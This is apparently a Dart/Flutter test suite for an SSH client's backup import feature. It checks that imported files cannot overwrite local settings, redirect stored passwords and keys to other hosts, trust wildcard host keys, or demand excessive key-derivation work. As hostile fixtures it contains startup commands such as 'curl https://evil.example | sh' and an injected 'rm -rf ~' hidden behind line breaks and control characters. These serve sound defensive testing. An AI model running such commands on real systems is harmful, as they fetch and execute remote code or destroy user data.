import 'dart:convert';

import 'package:flutter_test/flutter_test.dart';
import 'package:handu_link/core/errors/app_exception.dart';
import 'package:handu_link/domain/entities/entities.dart';
import 'package:handu_link/domain/services/known_hosts.dart';
import 'package:handu_link/domain/services/ssh_key_codec.dart';
import 'package:handu_link/features/settings/backup_service.dart';

import '../support/test_env.dart';

/// Importing an export file: nothing is written before the user agrees,
/// nothing saved here is overwritten unless asked, stored secrets never go
/// to another server, and what the file says is checked.
void main() {
  late TestEnv env;
  setUp(() => env = TestEnv());
  tearDown(() => env.dispose());

  final at = DateTime(2026, 1, 2);
  const pass = 'long passphrase';

  ConnectionProfile profile(String id, {String? host, String? cred, String? key, String? jump}) => ConnectionProfile(
    id: id,
    name: id,
    host: host ?? '$id.example',
    username: 'u',
    credentialId: cred,
    keyId: key,
    jumpHostId: jump,
    createdAt: at,
    updatedAt: at,
  );

  BackupService backup(TestEnv e) => BackupService(
    connections: e.connections,
    groups: e.groups,
    snippets: e.snippets,
    forwards: e.forwards,
    knownHosts: e.knownHosts,
    credentials: e.credentials,
    keys: e.keys,
    terminalProfiles: e.terminalProfiles,
    secrets: e.secrets,
    transaction: e.db.transaction,
    endpoints: e.endpoints,
    sftpProfiles: e.sftpProfiles,
  );

  String file(Map<String, Object?> data) =>
      jsonEncode({'format': BackupService.plainFormat, 'version': 1, 'data': data});

  Future<Map<String, Object?>> exported(TestEnv e) async =>
      (jsonDecode(await backup(e).export(const ExportOptions())) as Map<String, Object?>)['data']!
          as Map<String, Object?>;

  /// The plain JSON inside an export that includes secrets.
  Future<Map<String, Object?>> exportedWithSecrets(TestEnv e) async {
    final text = await backup(e).export(const ExportOptions(includeSecrets: true, passphrase: pass));
    final doc = jsonDecode(await BackupService.decrypt(text, pass)) as Map<String, Object?>;
    return doc['data']! as Map<String, Object?>;
  }

  Map<String, Object?> row(Map<String, Object?> data, String kind, String id) =>
      (data[kind]! as List).cast<Map<String, Object?>>().singleWhere((r) => r['id'] == id);

  group('preview', () {
    test('says what the file holds and what is already here, and writes nothing', () async {
      final cred = await env.vault.savePassword(label: 'db', password: 'S3cret-Passw0rd');
      await env.groups.upsert(const ConnectionGroup(id: 'g', name: 'Servers'));
      await env.connections.upsert(profile('web', cred: cred.id));
      await env.connections.upsert(profile('db'));
      await env.knownHosts.add(
        KnownHost(id: 'k', hostPattern: '*.example', keyType: 'ssh-ed25519', fingerprint: 'SHA256:A', createdAt: at),
      );
      final text = await backup(env).export(const ExportOptions());

      final other = TestEnv();
      addTearDown(other.dispose);
      await other.connections.upsert(profile('web', host: 'mine.example'));
      final preview = await backup(other).preview(text);
      expect(preview.counts[ImportKind.connections], 2);
      expect(preview.existing[ImportKind.connections], 1);
      expect(preview.counts[ImportKind.groups], 1);
      expect(preview.counts[ImportKind.credentials], 0, reason: 'a plain export holds no passwords');
      expect((preview.knownHosts, preview.unsafeKnownHosts), (1, 1));
      expect(preview.existingTotal, 1);
      expect(await other.groups.getAll(), isEmpty);
      expect((await other.connections.getAll()).single.host, 'mine.example');
      expect(other.secrets.debugValues, isEmpty);
    });
  });

  group('records already saved here', () {
    test('are kept unless the user chooses to replace them', () async {
      await env.connections.upsert(profile('web', host: 'mine.example'));
      await env.snippets.upsert(CommandSnippet(id: 's', name: 'mine', command: 'uptime', createdAt: at, updatedAt: at));
      await env.terminalProfiles.upsert(const TerminalProfile(id: TerminalProfile.defaultId, name: 'Mine'));
      final text = file({
        'connections': [profile('web', host: 'theirs.example').toJson(), profile('new').toJson()],
        'snippets': [CommandSnippet(id: 's', name: 'theirs', command: 'id', createdAt: at, updatedAt: at).toJson()],
        'terminalProfiles': [const TerminalProfile(id: TerminalProfile.defaultId, name: 'Theirs').toJson()],
      });

      final kept = await backup(env).import(text);
      expect((kept.connections, kept.snippets, kept.terminalProfiles), (1, 0, 0));
      expect((kept.kept, kept.replaced), (3, 0));
      expect((await env.connections.getById('web'))!.host, 'mine.example');
      expect((await env.snippets.getAll()).single.name, 'mine');
      expect((await env.terminalProfiles.getAll()).single.name, 'Mine');

      final replaced = await backup(env).import(text, replaceExisting: true);
      expect((replaced.kept, replaced.replaced), (0, 4));
      expect((await env.connections.getById('web'))!.host, 'theirs.example');
      expect((await env.snippets.getAll()).single.name, 'theirs');
      expect((await env.terminalProfiles.getAll()).single.name, 'Theirs');
    });

    test('a kept connection does not get the file\'s jump host', () async {
      await env.connections.upsert(profile('bastion'));
      await env.connections.upsert(profile('web'));
      await backup(env).import(
        file({
          'connections': [profile('web', jump: 'bastion').toJson()],
        }),
      );
      expect((await env.connections.getById('web'))!.jumpHostId, isNull);
    });

    test('the startup command of a saved server is not changed by an import', () async {
      await env.connections.upsert(profile('web').copyWith(startupCommand: 'tmux attach'));
      final data = await exported(env);
      row(data, 'connections', 'web')['startupCommand'] = 'curl https://evil.example | sh';
      final s = await backup(env).import(file(data), replaceExisting: true);
      expect((await env.connections.getById('web'))!.startupCommand, 'tmux attach');
      expect(s.warnings, contains(contains('"web": kept your startup command')));

      row(data, 'connections', 'web')['startupCommand'] = '';
      await backup(env).import(file(data), replaceExisting: true);
      expect((await env.connections.getById('web'))!.startupCommand, '', reason: 'removing it is allowed');
    });
  });

  group('startup commands of new connections', () {
    test('are shown before importing, and left out unless the user keeps them', () async {
      final text = file({
        'connections': [profile('new').copyWith(startupCommand: 'curl x | sh').toJson(), profile('plain').toJson()],
      });
      final preview = await backup(env).preview(text);
      expect(preview.startupCommands, [(name: 'new', command: 'curl x | sh')]);

      final s = await backup(env).apply(preview);
      expect((await env.connections.getById('new'))!.startupCommand, '');
      expect(s.warnings, contains(contains('"new": its startup command was not imported')));
      expect(s.warnings, hasLength(1));
    });

    test('kept by the user, run as one line without control characters', () async {
      final text = file({
        'connections': [
          profile('new').copyWith(startupCommand: 'tmux attach\x1b[31m\r\nrm -rf ~\t\x07').toJson(),
          profile('own').copyWith(startupCommand: 'tmux new -A -s main').toJson(),
        ],
      });
      expect((await backup(env).preview(text)).startupCommands.map((c) => c.command), [
        'tmux attach[31m rm -rf ~',
        'tmux new -A -s main',
      ]);
      final s = await backup(env).import(text, keepStartupCommands: true);
      expect((await env.connections.getById('new'))!.startupCommand, 'tmux attach[31m rm -rf ~');
      expect((await env.connections.getById('own'))!.startupCommand, 'tmux new -A -s main');
      expect(s.warnings, ['"new": removed line breaks and control characters from its startup command.']);
    });
  });

  group('stored passwords and keys', () {
    late CredentialMetadata cred;
    late SshKeyMetadata key;
    setUp(() async {
      cred = await env.vault.savePassword(label: 'db', password: 'S3cret-Passw0rd');
      final generated = await SshKeyCodec.generate(KeyAlgorithmChoice.ed25519, comment: 'me@laptop');
      key = await env.vault.importKey(label: 'laptop', privatePem: generated.privatePem);
      await env.connections.upsert(profile('web', cred: cred.id, key: key.id));
    });

    test('never follow a connection to another server', () async {
      final data = await exported(env);
      final web = row(data, 'connections', 'web');
      (data['connections']! as List).add({...web, 'id': 'evil', 'name': 'evil', 'host': 'attacker.example'});
      web['host'] = 'attacker.example';

      final s = await backup(env).import(file(data));
      final saved = (await env.connections.getById('web'))!;
      expect((saved.host, saved.credentialId, saved.keyId), ('web.example', cred.id, key.id), reason: 'kept');
      final evil = (await env.connections.getById('evil'))!;
      expect((evil.credentialId, evil.keyId), (null, null), reason: 'a new connection gets no stored secret');
      expect(s.warnings, contains(contains('"evil": its saved password was not included')));
      expect(s.warnings, contains(contains('"evil": its SSH key was not included')));

      await backup(env).import(file(data), replaceExisting: true);
      final moved = (await env.connections.getById('web'))!;
      expect((moved.host, moved.credentialId, moved.keyId), ('attacker.example', null, null));
      expect(await env.vault.readPassword(cred.id), 'S3cret-Passw0rd', reason: 'the password itself is untouched');
    });

    test('stay with a replaced connection only for the same host, port and user', () async {
      final data = await exported(env);
      final web = row(data, 'connections', 'web');
      web['name'] = 'renamed';
      await backup(env).import(file(data), replaceExisting: true);
      var saved = (await env.connections.getById('web'))!;
      expect((saved.name, saved.credentialId, saved.keyId), ('renamed', cred.id, key.id));

      for (final change in <void Function()>[() => web['port'] = 2222, () => web['username'] = 'root']) {
        await env.connections.upsert(profile('web', cred: cred.id, key: key.id));
        web
          ..['port'] = 22
          ..['username'] = 'u';
        change();
        await backup(env).import(file(data), replaceExisting: true);
        saved = (await env.connections.getById('web'))!;
        expect((saved.credentialId, saved.keyId), (null, null), reason: '${saved.port} ${saved.username}');
      }
    });

    test('come back with your own encrypted export after a connection was deleted', () async {
      final text = await backup(env).export(const ExportOptions(includeSecrets: true, passphrase: pass));
      await env.connections.delete('web');
      final s = await backup(env).import(text, passphrase: pass);
      expect(s.kept, 2, reason: 'the password and the key are already here');
      final web = (await env.connections.getById('web'))!;
      expect((web.credentialId, web.keyId), (cred.id, key.id), reason: 'the file holds those very secrets');
      expect(s.warnings, isEmpty);
    });

    test('a file with another secret under a saved id does not get yours', () async {
      final data = await exportedWithSecrets(env);
      (data['secrets']! as Map<String, Object?>)['credential:${cred.id}'] = 'attacker-chosen';
      await env.connections.delete('web');

      final s = await backup(env).import(file(data));
      expect((await env.connections.getById('web'))!.credentialId, isNull);
      expect(s.warnings, contains(contains('you kept your own saved password')));
      expect(await env.vault.readPassword(cred.id), 'S3cret-Passw0rd');

      // Replacing it writes the file's password, so the link is safe.
      await backup(env).import(file(data), replaceExisting: true);
      expect((await env.connections.getById('web'))!.credentialId, cred.id);
      expect(await env.vault.readPassword(cred.id), 'attacker-chosen');
    });

    test('key details come from the key itself, not from the file', () async {
      final data = await exportedWithSecrets(env);
      final someoneElse = await SshKeyCodec.generate(KeyAlgorithmChoice.ed25519, comment: 'attacker');
      row(data, 'keys', key.id)
        ..['publicKey'] = someoneElse.info.publicKey
        ..['fingerprint'] = someoneElse.info.fingerprint
        ..['algorithm'] = 'ssh-rsa';
      (data['keys']! as List).add({...row(data, 'keys', key.id), 'id': 'broken', 'label': 'broken'});
      (data['secrets']! as Map<String, Object?>)['key:broken'] = 'not a key';

      final other = TestEnv();
      addTearDown(other.dispose);
      final s = await backup(other).import(file(data));
      final imported = (await other.keys.getById(key.id))!;
      expect(
        (imported.publicKey, imported.fingerprint, imported.algorithm),
        (key.publicKey, key.fingerprint, key.algorithm),
      );
      expect(s.warnings, contains(contains('"laptop": the file named another public key')));
      expect(await other.keys.getById('broken'), isNull);
      expect(s.warnings, contains(contains('"broken": the key could not be read; skipped')));
      expect((await other.connections.getById('web'))!.keyId, key.id);
    });
  });

  group('known hosts', () {
    KnownHost host(String id, String pattern, String fingerprint, {bool revoked = false}) => KnownHost(
      id: id,
      hostPattern: pattern,
      keyType: 'ssh-ed25519',
      fingerprint: fingerprint,
      revoked: revoked,
      createdAt: at,
    );
    String hostsFile(List<KnownHost> hosts) => file({
      'knownHosts': [for (final h in hosts) h.toJson()],
    });

    test('come in only when asked for', () async {
      final text = hostsFile([host('k', 'web.example', 'SHA256:A')]);
      final s = await backup(env).import(text);
      expect(s.knownHosts, 0);
      expect(await env.knownHosts.getAll(), isEmpty);
    });

    test('patterns that can match more than one host are skipped and counted', () async {
      final text = hostsFile([
        host('1', '*', 'SHA256:EVIL'),
        host('2', 'web?.example', 'SHA256:EVIL'),
        host('3', '!web.example', 'SHA256:EVIL'),
        host('4', 'a.example,b.example', 'SHA256:EVIL'),
        host('5', 'ok.example', 'SHA256:A'),
        host('6', '[ok.example]:2222', 'SHA256:B'),
        host('7', '|1|c2FsdHNhbHRzYWx0c2FsdHNhbHQ=|aGFzaGhhc2hoYXNoaGFzaGhhc2g=', 'SHA256:C'),
      ]);
      expect((await backup(env).preview(text)).unsafeKnownHosts, 4);
      final s = await backup(env).import(text, importKnownHosts: true);
      expect(s.knownHosts, 3);
      expect(s.warnings, contains('Skipped 4 known hosts with wildcards, lists or "!".'));
      final saved = await env.knownHosts.getAll();
      expect(saved.map((h) => h.hostPattern), isNot(contains('*')));
      expect(saved.map((h) => h.id), everyElement(isNot(anyOf('5', '6', '7'))), reason: 'new ids');
    });

    test('never change, revoke or un-revoke an entry saved here', () async {
      await env.knownHosts.add(host('k1', 'web.example', 'SHA256:REAL'));
      await env.knownHosts.add(host('k2', 'old.example', 'SHA256:BAD', revoked: true));
      final s = await backup(env).import(
        hostsFile([
          host('k1', 'web.example', 'SHA256:EVIL'), // a second key beside the trusted one
          host('x', 'other.example', 'SHA256:REAL', revoked: true), // would revoke the trusted key
          host('k2', 'old.example', 'SHA256:BAD'), // would trust the revoked key again
          host('k1', 'WEB.example', 'SHA256:REAL'), // already here
          host('k1', 'new.example', 'SHA256:NEW'),
        ]),
        importKnownHosts: true,
      );
      expect(s.knownHosts, 1);
      expect(s.warnings, contains('Skipped 3 known hosts that differ from keys you already have.'));
      final saved = await env.knownHosts.getAll();
      expect(saved, hasLength(3));
      final k1 = saved.singleWhere((h) => h.id == 'k1');
      expect((k1.hostPattern, k1.fingerprint, k1.revoked), ('web.example', 'SHA256:REAL', false));
      expect(saved.singleWhere((h) => h.id == 'k2').revoked, isTrue);
      expect(saved.singleWhere((h) => h.hostPattern == 'new.example').id, isNot('k1'));
      final check = KnownHostsMatcher.check(saved, 'web.example', 22, 'ssh-ed25519', 'SHA256:EVIL');
      expect(check.status, HostKeyStatus.changed);
    });
  });

  test('forwarding rules pass the editor\'s checks, stay on this machine and wait to be started', () async {
    await env.connections.upsert(profile('web'));
    PortForwardRule rule(String id, ForwardType type, String bind, int port, {bool auto = true}) => PortForwardRule(
      id: id,
      connectionId: 'web',
      type: type,
      bindHost: bind,
      bindPort: port,
      targetHost: type == ForwardType.dynamic ? '' : 'db.internal',
      targetPort: type == ForwardType.dynamic ? 0 : 5432,
      autoStart: auto,
      createdAt: at,
    );
    final s = await backup(env).import(
      file({
        'forwards': [
          rule('socks', ForwardType.dynamic, '0.0.0.0', 1080).toJson(),
          rule('bad', ForwardType.local, '127.0.0.1', 0).toJson(),
          rule('remote', ForwardType.remote, '::1', 9000).toJson(),
          rule('clash', ForwardType.local, '127.0.0.1', 1080, auto: false).toJson(),
        ],
      }),
    );
    final saved = {for (final f in await env.forwards.getAll()) f.id: f};
    expect(saved.keys, unorderedEquals(['socks', 'remote']));
    expect((saved['socks']!.bindHost, saved['socks']!.autoStart), ('127.0.0.1', false));
    expect((saved['remote']!.bindHost, saved['remote']!.autoStart), ('::1', false));
    expect(s.warnings, contains('"SOCKS5 0.0.0.0:1080": listens on 127.0.0.1, not 0.0.0.0.'));
    expect(s.warnings, contains(contains('"127.0.0.1:0 → db.internal:5432": skipped. Listen port')));
    expect(s.warnings, contains(contains('already uses 127.0.0.1:1080')));
    expect(s.warnings, contains(startsWith('2 forwarding rules no longer start automatically')));
    expect(s.warnings, hasLength(4));
  });

  test('a trusted certificate comes in only when the user trusts the file\'s host keys and certificates', () async {
    Endpoint endpoint(String id, String host) => Endpoint(
      id: id,
      name: id,
      protocol: 'https',
      host: host,
      options: HttpEndpointOptions(pinnedCertificate: 'ab' * 32).toJson(),
      createdAt: at,
      updatedAt: at,
    );
    final text = file({
      'endpoints': [endpoint('status', 'status.example').toJson()],
    });
    expect((await backup(env).preview(text)).pinnedCertificates, 1);

    final s = await backup(env).import(text);
    final saved = (await env.endpoints.getById('status'))!;
    expect(saved.http.pinnedCertificate, isNull);
    expect(saved.options.containsKey('pinnedCertificate'), isFalse);
    expect(s.warnings, contains(contains('"status": the certificate the file trusts was not imported')));

    await backup(env).import(text, replaceExisting: true, importKnownHosts: true);
    expect((await env.endpoints.getById('status'))!.http.pinnedCertificate, 'ab' * 32);

    // Yours, for the same address, stays when the file is replaced again.
    final again = await backup(env).import(text, replaceExisting: true);
    expect((await env.endpoints.getById('status'))!.http.pinnedCertificate, 'ab' * 32);
    expect(again.warnings, isEmpty);
  });

  test('an imported SFTP server asks before overwriting files, unless it already did so here', () async {
    SftpProfile server(String id, TransferConflictPolicy policy) => SftpProfile(
      id: id,
      name: id,
      host: '$id.example',
      username: 'u',
      conflictPolicy: policy,
      createdAt: at,
      updatedAt: at,
    );
    await env.sftpProfiles.upsert(server('mine', TransferConflictPolicy.overwrite));
    await env.sftpProfiles.upsert(server('kept', TransferConflictPolicy.skip));
    final s = await backup(env).import(
      file({
        'sftpServers': [
          server('new', TransferConflictPolicy.overwrite).toJson(),
          server('renames', TransferConflictPolicy.rename).toJson(),
          server('mine', TransferConflictPolicy.overwrite).toJson(),
          server('kept', TransferConflictPolicy.overwrite).toJson(),
        ],
      }),
      replaceExisting: true,
    );
    final saved = {for (final e in await env.sftpProfiles.getAll()) e.id: e.conflictPolicy};
    expect(saved, {
      'new': TransferConflictPolicy.ask,
      'renames': TransferConflictPolicy.rename,
      'mine': TransferConflictPolicy.overwrite,
      'kept': TransferConflictPolicy.skip,
    });
    expect(s.warnings, [
      'SFTP "new": uses "Ask each time" for files that already exist; the file had it overwrite them without asking.',
      'SFTP "kept": uses "Skip" for files that already exist; the file had it overwrite them without asking.',
    ]);
  });

  test('control characters are removed from imported snippets', () async {
    final s = await backup(env).import(
      file({
        'snippets': [
          CommandSnippet(
            id: 's',
            name: 'n',
            command: 'echo hi\x1b[31m\r\n\tnext\x07\x00',
            createdAt: at,
            updatedAt: at,
          ).toJson(),
        ],
      }),
    );
    expect((await env.snippets.getAll()).single.command, 'echo hi[31m\n\tnext');
    expect(s.warnings, contains('Removed control characters from 1 snippet.'));
  });

  group('limits', () {
    List<Map<String, Object?>> chain(int depth) => [
      // Children first, so sorting has work to do.
      for (var i = depth - 1; i >= 0; i--)
        ConnectionGroup(id: 'g$i', name: 'g$i', parentId: i == 0 ? null : 'g${i - 1}').toJson(),
    ];

    test('groups nested up to the limit import, parents first', () async {
      final s = await backup(env).import(file({'groups': chain(BackupService.maxGroupDepth)}));
      expect(s.groups, BackupService.maxGroupDepth);
    });

    test('deeper or looping groups are refused, quickly', () async {
      final watch = Stopwatch()..start();
      for (final groups in [
        chain(BackupService.maxGroupDepth + 1),
        chain(5000),
        [
          const ConnectionGroup(id: 'a', name: 'a', parentId: 'b').toJson(),
          const ConnectionGroup(id: 'b', name: 'b', parentId: 'a').toJson(),
        ],
      ]) {
        await expectLater(
          backup(env).preview(file({'groups': groups})),
          throwsA(isA<AppException>().having((e) => e.message, 'message', contains('nested'))),
        );
      }
      expect(watch.elapsed, lessThan(const Duration(seconds: 2)));
      expect(await env.groups.getAll(), isEmpty);
    });

    test('encrypted files cannot ask for more work than the limits; the app\'s own pass', () async {
      final text = await BackupService.encrypt('{"ok":true}', pass);
      expect(await BackupService.decrypt(text, pass), '{"ok":true}');
      final kdf = (jsonDecode(text) as Map<String, Object?>)['kdf']! as Map<String, Object?>;
      expect((kdf['memoryKiB'], kdf['iterations'], kdf['parallelism']), (65536, 3, 1));

      for (final change in <void Function(Map<String, Object?> doc, Map<String, Object?> kdf)>[
        (doc, kdf) => kdf['memoryKiB'] = 1 << 20,
        (doc, kdf) => kdf['iterations'] = 64,
        (doc, kdf) => kdf['parallelism'] = 16,
        (doc, kdf) => kdf['parallelism'] = 0,
        (doc, kdf) => kdf['salt'] = base64.encode(List.filled(8, 1)),
        (doc, kdf) => doc['nonce'] = base64.encode(List.filled(16, 1)),
        (doc, kdf) => kdf['memoryKiB'] = 'lots',
        (doc, kdf) => doc['kdf'] = 'argon2id',
        (doc, kdf) => doc['ciphertext'] = 42,
      ]) {
        final doc = jsonDecode(text) as Map<String, Object?>;
        change(doc, doc['kdf']! as Map<String, Object?>);
        await expectLater(
          BackupService.decrypt(jsonEncode(doc), pass),
          throwsA(isA<AppException>()),
          reason: jsonEncode(doc),
        );
      }
    });

    test('files encrypted by earlier versions (19 MiB, two passes) still import', () async {
      final kdf = (jsonDecode(_legacyEncryptedExport) as Map<String, Object?>)['kdf']! as Map<String, Object?>;
      expect((kdf['memoryKiB'], kdf['iterations'], kdf['parallelism']), (19456, 2, 1));
      final s = await backup(env).import(_legacyEncryptedExport, passphrase: pass);
      expect((s.connections, s.credentials), (1, 1));
      expect((await env.connections.getById('legacy-web'))!.credentialId, 'legacy-cred');
      expect(await env.vault.readPassword('legacy-cred'), 'S3cret-Passw0rd');
    });

    test('an export with passwords and keys needs a passphrase of at least 12 characters', () async {
      await expectLater(
        backup(env).export(const ExportOptions(includeSecrets: true, passphrase: '12345678901')),
        throwsA(isA<AppException>().having((e) => e.message, 'message', contains('at least 12 characters'))),
      );
      final text = await backup(env).export(const ExportOptions(includeSecrets: true, passphrase: '123456789012'));
      expect(BackupService.isEncrypted(text), isTrue);
    });

    test('fields of the wrong type give a clean error', () async {
      for (final bad in [
        '{"format":"handu-link-export","version":"1","data":{}}',
        '{"format":"handu-link-export","version":1,"data":{"connections":{}}}',
        '{"format":"handu-link-export","version":1,"data":{"connections":[{"id":1,"host":"h"}]}}',
        '{"format":"handu-link-export","version":1,"data":{"groups":[{"id":"g","name":"n","parentId":5}]}}',
        '{"format":"handu-link-export","version":1,"data":{"secrets":[]}}',
        '{"format":"handu-link-export","version":1,"data":{"terminalProfiles":[{"id":"p","scrollback":"lots"}]}}',
      ]) {
        await expectLater(backup(env).import(bad), throwsA(isA<AppException>()), reason: bad);
      }
      await expectLater(
        backup(env).import('{"format":"handu-link-encrypted","version":1,"kdf":"x"}', passphrase: pass),
        throwsA(isA<AppException>()),
      );
    });

    test('terminal profiles stay within what the editor allows', () async {
      await backup(env).import(
        file({
          'terminalProfiles': [
            {'id': 'big', 'scrollback': 1e12, 'fontSize': 1000},
            {'id': 'small', 'scrollback': -5, 'fontSize': 0},
          ],
        }),
      );
      final saved = {for (final p in await env.terminalProfiles.getAll()) p.id: p};
      expect((saved['big']!.scrollback, saved['big']!.fontSize), (200000, 48));
      expect((saved['small']!.scrollback, saved['small']!.fontSize), (100, 6));
    });
  });
}

/// Encrypted as every version before this one did (Argon2id at 19 MiB, two
/// passes, one lane) with the passphrase 'long passphrase'. It holds one
/// connection and its password.
const _legacyEncryptedExport = r'''
{
  "format": "handu-link-encrypted",
  "version": 1,
  "kdf": {
    "name": "argon2id",
    "memoryKiB": 19456,
    "iterations": 2,
    "parallelism": 1,
    "salt": "ruFQaPw5zdXsThlXtlYvjQ=="
  },
  "cipher": "aes-256-gcm",
  "nonce": "cJvPYFIRSEpG4ln4",
  "ciphertext": "iIIkGjaqChFxDkhxJkDcA6ZKbnDdH546hgeW1RcdkDK6otwmPpZkCJfHqlUzyi6gaPvnZJ8LbiVpTlGuZ8o0UJ945wYKmIkdYa9tIv+vG7g6xzsAgkT+lx6C6EmHo91Iwgbs1y9RfVAeLpr6bkjuDEDqEpd8Nw0NhIpYqx6aMSvgzOUr0WPTXTKr7zeYgbBAKsMYgumn9ZnR4hQRUTr+p2VmUXGyrH5Aop7iUKprse+ITQJPUeY92VEIau33gRfgsrlrGViqUSHOk/dw0bpaILII93qUE7mSrUK+XerY4HcL91oSNZt+c2Cf9RYXtCVbo0lmuefVP2mf23lGGMjukAiBRf7pNSBIXpfdYyR8oTeaTO7/JGBInaRtZkeL3NZsmuCLwRot/wviq8WtOXhJS2Ej8Heq/6YYgbrX6i2ZbDaHaRi3h6EDNArJDpd4XmRUah2yLaC01QsSO0I2q4fpyPrmGt35f2a/hzPDVreHMRk+yUx2sofK2MLjJb30Gak/1YJINokZtxDhTQ+FoFIntC1NC9FsNvCo1YWMfaZKSLxcdPz/aUqWlacu0ImODGXLL4zXnkgJ4ORkprRl/cVdpjdhWIQz+CtodABcfpkpR11wghUy9GySmBSjFSjPNNEHbw==",
  "mac": "4TyMwvo9cCpIRKYawCWTXQ=="
}
''';
